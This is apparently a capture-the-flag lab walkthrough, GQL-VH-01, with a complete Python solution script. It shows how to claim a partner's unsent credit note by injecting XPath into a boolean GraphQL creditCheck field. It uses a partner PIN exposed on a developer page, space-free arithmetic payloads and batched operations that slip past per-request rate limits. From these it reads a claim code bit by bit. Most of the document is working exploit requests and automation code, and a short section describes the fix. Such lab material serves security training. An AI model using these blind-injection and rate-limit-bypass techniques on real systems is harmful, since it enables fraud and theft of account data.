# GQL-VH-01 · Credit check: one bit per alias, batched past the limit

**Goal:** claim credit note CN-2026-0417 (approved, its letter not yet sent) with its per-reset claim code.
**Engine:** JDK JAXP (Temurin 21.0.13), XPath 1.0. **API:** Partner GraphQL, `http://127.0.0.1:8780/partners/graphql` (introspection off).
**Account:** jordan.reyes, for the developer page that holds the sandbox partner's sign-in.

## 1. A partner token

Sign in to the portal as jordan.reyes and open **Developers > GraphQL** (`/developers/graphql`). Its
Partner API section signs in the sandbox partner with a sample request:

```http
POST /partners/graphql HTTP/1.1
Host: 127.0.0.1:8780
Content-Type: application/json

{
  "query": "mutation { partnerLogin(email: \"accounts@fennwick-bakeries.example\", pin: \"32571365\") { token expires } }"
}
```

```bash
curl -s -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/partners/graphql <<'JSON'
{
  "query": "mutation { partnerLogin(email: \"accounts@fennwick-bakeries.example\", pin: \"32571365\") { token expires } }"
}
JSON
```

The answer holds a partner token for Fennwick Bakeries Ltd (account CA-10023). In a shell:

```bash
PTOKEN=$(curl -s -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/partners/graphql <<'JSON' | sed -E 's/.*"token": ?"([^"]+)".*/\1/'
{"query": "mutation { partnerLogin(email: \"accounts@fennwick-bakeries.example\", pin: \"32571365\") { token expires } }"}
JSON
)
```

The partner onboarding pack documents three more fields: `creditCheck(amount: String!): Boolean!` ("Whether an order
of this amount fits within your account's available trade credit … False when the order does not fit or the check
cannot be made. Limited to 3 requests a minute and 10 checks per operation"), `creditNotes` and
`fileClaim(creditNote: ID!, claimCode: String!)`. A misspelt name (`creditNote`, `fileClaims`) gets the right one
suggested.

## 2. The credit notes and the claim code

```http
POST /partners/graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <partner token>
Content-Type: application/json

{
  "query": "{ creditNotes { id issued amount currency reason status } }"
}
```

```bash
curl -s -H "Authorization: Bearer $PTOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/partners/graphql <<'JSON'
{
  "query": "{ creditNotes { id issued amount currency reason status } }"
}
JSON
```

Four notes, oldest first: CN-2026-0311 (CLAIMED), CN-2026-0352 (AVAILABLE, 318.40), CN-2026-0390 (CLAIMED) and
**CN-2026-0417**, 4860.00 GBP, "Service credit: October platform outage", **APPROVED**: "the letter with the claim code is
on its way to your finance contact". Ask fileClaim for the code's format with a code that cannot be right:

```http
POST /partners/graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <partner token>
Content-Type: application/json

{
  "query": "mutation { fileClaim(creditNote: \"CN-2026-0417\", claimCode: \"?\") { id } }"
}
```

```bash
curl -s -H "Authorization: Bearer $PTOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/partners/graphql <<'JSON'
{
  "query": "mutation { fileClaim(creditNote: \"CN-2026-0417\", claimCode: \"?\") { id } }"
}
JSON
```

`"A claim code is 10 characters: capital letters and digits, without I, O, 0 or 1."` (`VALIDATION`, which costs no
attempt). 32 characters, 10 positions, 10 attempts every 5 minutes: the code has to be read, not guessed.

## 3. The oracle and its first layer: everything wrong is false

```http
POST /partners/graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <partner token>
Content-Type: application/json

{
  "query": "{ a: creditCheck(amount: \"2500.00\") b: creditCheck(amount: \"2 500.00\") c: creditCheck(amount: \"999999\") d: creditCheck(amount: \"2500'\") e: creditCheck(amount: \"2500 or 1=1\") }"
}
```

```bash
curl -s -H "Authorization: Bearer $PTOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/partners/graphql <<'JSON'
{
  "query": "{ a: creditCheck(amount: \"2500.00\") b: creditCheck(amount: \"2 500.00\") c: creditCheck(amount: \"999999\") d: creditCheck(amount: \"2500'\") e: creditCheck(amount: \"2500 or 1=1\") }"
}
JSON
```

`a` and `b` are true (spaces are thousands separators and are removed), `c` is false (Fennwick's credit limit is
195,000 less 4,527.81 of open and overdue invoices). `d` and `e` are false as well, exactly like an order that does
not fit: errors are answered `false`. An amount that does not start with a number (`"lots"`) is the only thing that
gets an error (`VALIDATION`, "such as 2500.00"). One answer is one bit, and you cannot tell a failed check from a
`false`. So ask a question whose answer you know:

```http
POST /partners/graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <partner token>
Content-Type: application/json

{
  "query": "{ a: creditCheck(amount: \"999999\") b: creditCheck(amount: \"999999*0\") c: creditCheck(amount: \"999999-999999\") }"
}
```

```bash
curl -s -H "Authorization: Bearer $PTOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/partners/graphql <<'JSON'
{
  "query": "{ a: creditCheck(amount: \"999999\") b: creditCheck(amount: \"999999*0\") c: creditCheck(amount: \"999999-999999\") }"
}
JSON
```

`999999` is false, but `999999*0` and `999999-999999` are **true**: the service checks that the amount starts with a
number and compares the rest as an expression, `available credit >= <amount>`:

```
/crm/customers/customer[@id='{customer}']/billing[credit-limit - sum(invoices/invoice[@status='open' or @status='overdue']/@amount) >= {amount}]
```

## 4. Second layer: no spaces, 96 characters

`2500 or 1=1` came back false because the spaces are removed before the check: `2500or1=1` is not an expression
JAXP can read (its lexer does not split `0or`). Words such as `or` and `and` need spaces; arithmetic does not. Make
the amount large unless a condition holds:

```
9999999*not(CONDITION)
```

`not(true)` is 0, so the amount is 0 and the check is **true**; `not(false)` is 1, the amount is 9,999,999 and the
check is **false**. Amounts longer than 96 characters are refused ("amount is too long."), so every condition has to
be short: the predicate runs on the account's `billing` element, so paths are relative to it.

## 5. Third layer: 3 requests a minute, 10 checks per operation, but a batch is one request

```http
POST /partners/graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <partner token>
Content-Type: application/json

{
  "query": "{ c0: creditCheck(amount: \"1\") c1: creditCheck(amount: \"1\") c2: creditCheck(amount: \"1\") c3: creditCheck(amount: \"1\") c4: creditCheck(amount: \"1\") c5: creditCheck(amount: \"1\") c6: creditCheck(amount: \"1\") c7: creditCheck(amount: \"1\") c8: creditCheck(amount: \"1\") c9: creditCheck(amount: \"1\") c10: creditCheck(amount: \"1\") }"
}
```

```bash
curl -s -H "Authorization: Bearer $PTOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/partners/graphql <<'JSON'
{
  "query": "{ c0: creditCheck(amount: \"1\") c1: creditCheck(amount: \"1\") c2: creditCheck(amount: \"1\") c3: creditCheck(amount: \"1\") c4: creditCheck(amount: \"1\") c5: creditCheck(amount: \"1\") c6: creditCheck(amount: \"1\") c7: creditCheck(amount: \"1\") c8: creditCheck(amount: \"1\") c9: creditCheck(amount: \"1\") c10: creditCheck(amount: \"1\") }"
}
JSON
```

`"An operation can use creditCheck at most 10 times."` (`TOO_MANY_ALIASES`) and a fourth request inside a minute
gets `RATE_LIMITED`. The developer page's **Variables and batching** says clients can send up to 10 operations as a
JSON array, and the gateway counts the HTTP request: ten operations of ten aliases is **100 checks in one request**.
Keep one thing in mind: `creditCheck` is `Boolean!`, so one alias that fails (a `VALIDATION` error) makes the whole
operation's `data` null.

## 6. Request one: calibrate and map

One operation with five aliases (in a batch of its own, or with other operations):

```http
POST /partners/graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <partner token>
Content-Type: application/json

[
  {
    "query": "{ c0: creditCheck(amount: \"9999999*not(1=1)\") c1: creditCheck(amount: \"9999999*not(1=2)\") c2: creditCheck(amount: \"9999999*not(name(*[5])='credit-notes')\") c3: creditCheck(amount: \"9999999*not(credit-notes/note[4]/@id='CN-2026-0417')\") c4: creditCheck(amount: \"9999999*not(string-length(credit-notes/note[4]/@claim-code)=10)\") }"
  }
]
```

```bash
curl -s -H "Authorization: Bearer $PTOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/partners/graphql <<'JSON'
[
  {
    "query": "{ c0: creditCheck(amount: \"9999999*not(1=1)\") c1: creditCheck(amount: \"9999999*not(1=2)\") c2: creditCheck(amount: \"9999999*not(name(*[5])='credit-notes')\") c3: creditCheck(amount: \"9999999*not(credit-notes/note[4]/@id='CN-2026-0417')\") c4: creditCheck(amount: \"9999999*not(string-length(credit-notes/note[4]/@claim-code)=10)\") }"
  }
]
JSON
```

`c0` true and `c1` false: the oracle works. `name(*[5])='credit-notes'`: billing's fifth child holds the credit
notes, in the same order as `creditNotes` returned them, so CN-2026-0417 is `credit-notes/note[4]` (true). The
claim code's attribute follows the API's naming (`claimCode`, as `creditNotes` is `credit-notes` and `creditLimit`
is `credit-limit`): `string-length(credit-notes/note[4]/@claim-code)=10` is true. The full path from `/crm/customers` would not fit in 96
characters once wrapped; the relative positional one does.

## 7. Request two: every bit of the code

Number the 32 characters `ABCDEFGHJKLMNPQRSTUVWXYZ23456789` from 0 to 31. Five questions per character, one per bit: is the character among
those whose number has bit *b* set?

```
9999999*not(contains('BDFHKMPRTVXZ3579',substring(credit-notes/note[4]/@claim-code,1,1)))
```

That is 89 characters. The five sets are `BDFHKMPRTVXZ3579`, `CDGHLMQRUVYZ4589`, `EFGHNPQRWXYZ6789`, `JKLMNPQR23456789` and
`STUVWXYZ23456789`. Ten characters × five bits = 50 questions: five operations of ten aliases, sent as one batch. The
first operation (characters 1 and 2):

```http
POST /partners/graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <partner token>
Content-Type: application/json

[
  {
    "query": "{ c0: creditCheck(amount: \"9999999*not(contains('BDFHKMPRTVXZ3579',substring(credit-notes/note[4]/@claim-code,1,1)))\") c1: creditCheck(amount: \"9999999*not(contains('CDGHLMQRUVYZ4589',substring(credit-notes/note[4]/@claim-code,1,1)))\") c2: creditCheck(amount: \"9999999*not(contains('EFGHNPQRWXYZ6789',substring(credit-notes/note[4]/@claim-code,1,1)))\") c3: creditCheck(amount: \"9999999*not(contains('JKLMNPQR23456789',substring(credit-notes/note[4]/@claim-code,1,1)))\") c4: creditCheck(amount: \"9999999*not(contains('STUVWXYZ23456789',substring(credit-notes/note[4]/@claim-code,1,1)))\") c5: creditCheck(amount: \"9999999*not(contains('BDFHKMPRTVXZ3579',substring(credit-notes/note[4]/@claim-code,2,1)))\") c6: creditCheck(amount: \"9999999*not(contains('CDGHLMQRUVYZ4589',substring(credit-notes/note[4]/@claim-code,2,1)))\") c7: creditCheck(amount: \"9999999*not(contains('EFGHNPQRWXYZ6789',substring(credit-notes/note[4]/@claim-code,2,1)))\") c8: creditCheck(amount: \"9999999*not(contains('JKLMNPQR23456789',substring(credit-notes/note[4]/@claim-code,2,1)))\") c9: creditCheck(amount: \"9999999*not(contains('STUVWXYZ23456789',substring(credit-notes/note[4]/@claim-code,2,1)))\") }"
  }
]
```

```bash
curl -s -H "Authorization: Bearer $PTOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/partners/graphql <<'JSON'
[
  {
    "query": "{ c0: creditCheck(amount: \"9999999*not(contains('BDFHKMPRTVXZ3579',substring(credit-notes/note[4]/@claim-code,1,1)))\") c1: creditCheck(amount: \"9999999*not(contains('CDGHLMQRUVYZ4589',substring(credit-notes/note[4]/@claim-code,1,1)))\") c2: creditCheck(amount: \"9999999*not(contains('EFGHNPQRWXYZ6789',substring(credit-notes/note[4]/@claim-code,1,1)))\") c3: creditCheck(amount: \"9999999*not(contains('JKLMNPQR23456789',substring(credit-notes/note[4]/@claim-code,1,1)))\") c4: creditCheck(amount: \"9999999*not(contains('STUVWXYZ23456789',substring(credit-notes/note[4]/@claim-code,1,1)))\") c5: creditCheck(amount: \"9999999*not(contains('BDFHKMPRTVXZ3579',substring(credit-notes/note[4]/@claim-code,2,1)))\") c6: creditCheck(amount: \"9999999*not(contains('CDGHLMQRUVYZ4589',substring(credit-notes/note[4]/@claim-code,2,1)))\") c7: creditCheck(amount: \"9999999*not(contains('EFGHNPQRWXYZ6789',substring(credit-notes/note[4]/@claim-code,2,1)))\") c8: creditCheck(amount: \"9999999*not(contains('JKLMNPQR23456789',substring(credit-notes/note[4]/@claim-code,2,1)))\") c9: creditCheck(amount: \"9999999*not(contains('STUVWXYZ23456789',substring(credit-notes/note[4]/@claim-code,2,1)))\") }"
  }
]
JSON
```

Add the four other operations (characters 3–4, 5–6, 7–8, 9–10) to the same JSON array. For each character, the bits
that came back true add up to its number: true, false, true, false, false is 1 + 4 = 5, the sixth character, `F`.
Ten characters later you have the code, for example `K7M2XQ9PZA` (it changes at every reset). Two `creditCheck`
requests in all, within the gateway's three a minute.

## 8. Claim the credit note

```http
POST /partners/graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <partner token>
Content-Type: application/json

{
  "query": "mutation($n: ID!, $c: String!) { fileClaim(creditNote: $n, claimCode: $c) { id amount currency status appliedTo claimed } }",
  "variables": {
    "n": "CN-2026-0417",
    "c": "<claim code>"
  }
}
```

```bash
curl -s -H "Authorization: Bearer $PTOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/partners/graphql <<'JSON'
{
  "query": "mutation($n: ID!, $c: String!) { fileClaim(creditNote: $n, claimCode: $c) { id amount currency status appliedTo claimed } }",
  "variables": {
    "n": "CN-2026-0417",
    "c": "<claim code>"
  }
}
JSON
```

`"status": "CLAIMED"`, 4860.00 GBP, `"appliedTo": "Your next invoice"`. The lab is solved.

## The patched build

The amount must be a number (up to 9 digits and 2 decimals, once the separators are removed) and reaches the
expression only as `number($amount)`: `999999*0` gets `VALIDATION`, so the oracle never flips, and the claim code
stays unread.

## Solution script

The complete solution, Python 3 standard library only. Run it against your range with `python3 solution.py --url http://127.0.0.1:8780 --password '<lab account password>'` (the password is on the dashboard's Accounts page). It prints one JSON line when it worked.

```python
#!/usr/bin/env python3
"""GQL-VH-01 · Credit check: one bit, three requests a minute. Reference solution.

Reads the per-reset claim code of credit note CN-2026-0417 through the Partner API's creditCheck, which answers only
true or false, three requests a minute and ten checks per operation, by sending ten operations in one batch: one
request maps the record and calibrates, one more reads every bit of the code. Then claims the credit note with it.
Python 3 standard library only. Usage: python3 solution.py --url http://127.0.0.1:8780 --password '<password>'
"""
import argparse
import html
import http.cookiejar
import json
import os
import re
import string
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

USER = "jordan.reyes"
NOTE = "CN-2026-0417"
PER_OPERATION = 10          # the gateway's limit of creditCheck uses in one operation
BATCH = 10                  # operations in one request (Developers > GraphQL > Variables and batching)
FALSE_LEFT = "9999999*not({})"   # more than any credit limit unless the condition is true; needs no spaces


def log(message):
    print(message, file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": "GQL-VH-01", **fields}))
    sys.exit(0 if ok else 1)


class Portal:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.token = None
        self.requests = 0

    def http(self, path, data=None, headers=None):
        self.requests += 1
        req = urllib.request.Request(self.base + path, data=data, headers=headers or {},
                                     method="POST" if data is not None else "GET")
        try:
            with self.opener.open(req, timeout=30) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace")

    def sign_in(self, username, password):
        _, page = self.http("/login")
        csrf = re.search(r'name="csrf_token" value="([^"]+)"', page)
        form = urllib.parse.urlencode({"username": username, "password": password,
                                       "csrf_token": csrf.group(1) if csrf else ""}).encode()
        status, page = self.http("/login", form, {"Content-Type": "application/x-www-form-urlencoded"})
        if status != 200 or 'name="password"' in page:
            finish(False, reason=f"could not sign in as {username}")

    def gql(self, body):
        """POST /partners/graphql with one operation (a dict) or a batch (a list); the parsed JSON."""
        headers = {"Content-Type": "application/json"}
        if self.token:
            headers["Authorization"] = f"Bearer {self.token}"
        status, text = self.http("/partners/graphql", json.dumps(body).encode(), headers)
        try:
            return json.loads(text)
        except ValueError:
            finish(False, reason=f"/partners/graphql answered HTTP {status} without JSON")


def ask(portal, conditions):
    """Each XPath condition's truth, through creditCheck: ten aliases per operation, ten operations per request.
    Waits out the gateway's per-minute limit when it is reached. None for an alias whose operation failed."""
    answers = []
    for start in range(0, len(conditions), PER_OPERATION * BATCH):
        chunk = conditions[start:start + PER_OPERATION * BATCH]
        ops = []
        for o in range(0, len(chunk), PER_OPERATION):
            aliases = " ".join(f'c{i}: creditCheck(amount: "{FALSE_LEFT.format(cond)}")'
                               for i, cond in enumerate(chunk[o:o + PER_OPERATION]))
            ops.append({"query": "{ " + aliases + " }"})
        for attempt in range(3):
            results = portal.gql(ops)
            codes = {e.get("extensions", {}).get("code") for r in results for e in r.get("errors") or []}
            if "RATE_LIMITED" not in codes:
                break
            log("creditCheck: 3 requests a minute reached; waiting 61 seconds")
            time.sleep(61)
        for o, result in enumerate(results):
            n = min(PER_OPERATION, len(chunk) - o * PER_OPERATION)
            data = result.get("data") or {}
            answers += [data.get(f"c{i}") if data else None for i in range(n)]
    return answers


def main():
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--url", default="http://127.0.0.1:8780")
    ap.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = ap.parse_args()
    if not args.password:
        print("Give the lab account password with --password or LAB_ACCOUNT_PASSWORD.", file=sys.stderr)
        sys.exit(2)
    p = Portal(args.url)

    # 1. The sandbox partner's e-mail address and API PIN are on Developers > GraphQL > Partner API.
    p.sign_in(USER, args.password)
    _, docs = p.http("/developers/graphql")
    found = re.search(r'partnerLogin\(email: \\"([^\\"]+)\\", pin: \\"(\d+)\\"\)', html.unescape(docs))
    if not found:
        finish(False, reason="no partner sign-in sample on /developers/graphql")
    email, pin = found.groups()
    login = p.gql({"query": "mutation($e: String!, $p: String!) { partnerLogin(email: $e, pin: $p) { token } }",
                   "variables": {"e": email, "p": pin}})
    p.token = ((login.get("data") or {}).get("partnerLogin") or {}).get("token")
    if not p.token:
        finish(False, reason=f"partnerLogin failed for {email}")
    log(f"signed in to the Partner API as {email}")

    # 2. The credit notes, in document order: the approved one is the target.
    notes = (p.gql({"query": "{ creditNotes { id status } }"}).get("data") or {}).get("creditNotes") or []
    position = next((i + 1 for i, n in enumerate(notes) if n["id"] == NOTE), None)
    if position is None:
        finish(False, reason=f"{NOTE} is not among the account's credit notes")
    log(f"credit notes: {[(n['id'], n['status']) for n in notes]}; {NOTE} is number {position}")

    # 3. The claim code's format, from fileClaim's validation message (a malformed code costs no attempt).
    refused = p.gql({"query": f'mutation {{ fileClaim(creditNote: "{NOTE}", claimCode: "?") {{ id }} }}'})
    message = (refused.get("errors") or [{}])[0].get("message", "")
    length = int(re.search(r"(\d+) characters", message).group(1))
    excluded = set(re.search(r"without ([^.]+)", message).group(1).replace(" or ", ", ").split(", "))
    alphabet = "".join(ch for ch in string.ascii_uppercase + string.digits if ch not in excluded)
    log(f"claim codes: {length} characters of {alphabet}")

    # 4. One request: calibrate the oracle and check the map. The amount sits after `>=` in a numeric comparison,
    #    spaces are stripped, so a condition is wrapped as 9999999*not(condition): true when the condition holds.
    code = f"credit-notes/note[{position}]/@claim-code"
    checks = ["1=1", "1=2", "name(*[5])='credit-notes'", f"credit-notes/note[{position}]/@id='{NOTE}'",
              f"string-length({code})={length}"]
    calibration = ask(p, checks)
    log(f"calibration and map: {dict(zip(checks, calibration))}")
    if calibration[:2] != [True, False]:
        finish(False, reason="creditCheck does not evaluate the amount as XPath (no oracle): the injection is blocked",
               requests=p.requests)
    if not all(calibration[2:]):
        finish(False, reason="the credit note's claim code is not where the map says", requests=p.requests)

    # 5. One more request: every bit of every character, five questions a character, 100 questions a request.
    bits = len(alphabet).bit_length() - 1
    sets = ["".join(ch for k, ch in enumerate(alphabet) if k >> b & 1) for b in range(bits)]
    questions = [f"contains('{s}',substring({code},{i},1))" for i in range(1, length + 1) for s in sets]
    answers = ask(p, questions)
    if None in answers:
        finish(False, reason="some checks failed", requests=p.requests)
    claim = "".join(alphabet[sum(answers[(i * bits) + b] << b for b in range(bits))] for i in range(length))
    log(f"claim code: {claim}")

    # 6. Claim the credit note with it.
    result = p.gql({"query": "mutation($n: ID!, $c: String!) { fileClaim(creditNote: $n, claimCode: $c) "
                             "{ id amount currency status appliedTo } }", "variables": {"n": NOTE, "c": claim}})
    claimed = (result.get("data") or {}).get("fileClaim")
    if not claimed or claimed.get("status") != "CLAIMED":
        finish(False, reason="fileClaim refused the code: " + json.dumps(result.get("errors")), claim_code=claim,
               requests=p.requests)
    finish(True, credit_note=NOTE, claim_code=claim, amount=claimed["amount"], currency=claimed["currency"],
           requests=p.requests)


if __name__ == "__main__":
    main()
```
